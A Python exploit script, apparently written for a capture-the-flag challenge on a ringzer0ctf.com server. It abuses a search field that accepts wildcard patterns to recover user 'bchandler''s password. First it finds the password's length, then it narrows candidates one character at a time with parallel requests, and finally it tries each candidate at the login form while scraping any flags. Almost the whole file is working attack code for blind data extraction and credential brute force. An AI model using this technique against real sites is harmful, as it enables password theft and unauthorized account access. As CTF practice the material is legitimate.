#!/usr/bin/env python3
import concurrent.futures
import html
import re
import string
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10357/"
ORG = "The Singing Artichoke"
LOGIN = "bchandler"
ALPHABET = string.ascii_letters + string.digits + "-"
WORKERS = 8


def clean(s):
    return re.sub(r"\s+", " ", html.unescape(re.sub(r"<[^>]+>", " ", s))).strip()


def post(data, opener=None):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE, data=body, headers={"User-Agent": "codex-farmer2-row2/1.0", "Content-Type": "application/x-www-form-urlencoded"})
    if opener is None:
        rctx = urllib.request.urlopen(req, timeout=8)
    else:
        rctx = opener.open(req, timeout=8)
    with rctx as r:
        return r.read().decode("utf-8", errors="replace")


def names_for(pattern):
    text = post({"search": "search", "user##password": pattern})
    return {clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)}


def matches(pattern):
    try:
        return ORG in names_for(pattern)
    except Exception:
        return False


def filt(candidates):
    out = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs = {ex.submit(matches, c): c for c in candidates}
        for fut in concurrent.futures.as_completed(futs):
            if fut.result():
                out.append(futs[fut])
    return sorted(out)


def login(password):
    jar = urllib.request.HTTPCookieProcessor()
    opener = urllib.request.build_opener(jar)
    opener.open(urllib.request.Request(BASE, headers={"User-Agent": "codex-farmer2-row2/1.0"}), timeout=8).read()
    text = post({"login": "login", "user##login": LOGIN, "user##password": password}, opener)
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return "Invalid credentials" not in c, flags, c


def main():
    length = 0
    while matches("_" * (length + 1)):
        length += 1
    print(f"length={length}", flush=True)
    cur = [""]
    for size in range(1, length + 1):
        cur = filt([p + ch for p in cur for ch in ALPHABET])
        # Collapse case variants for the next round. Login testing can try the variants at the end.
        lower_seen = {}
        for c in cur:
            lower_seen.setdefault(c.lower(), c)
        cur = sorted(lower_seen.values())
        print(f"size={size} count={len(cur)} sample={cur[:20]}", flush=True)
        if not cur:
            return
    for pw in cur:
        variants = {pw, pw.lower(), pw.upper()}
        for v in sorted(variants):
            ok, flags, snippet = login(v)
            print(f"TRY password={v!r} ok={ok} flags={flags}", flush=True)
            if ok or flags:
                print(snippet[:2000], flush=True)


if __name__ == "__main__":
    main()
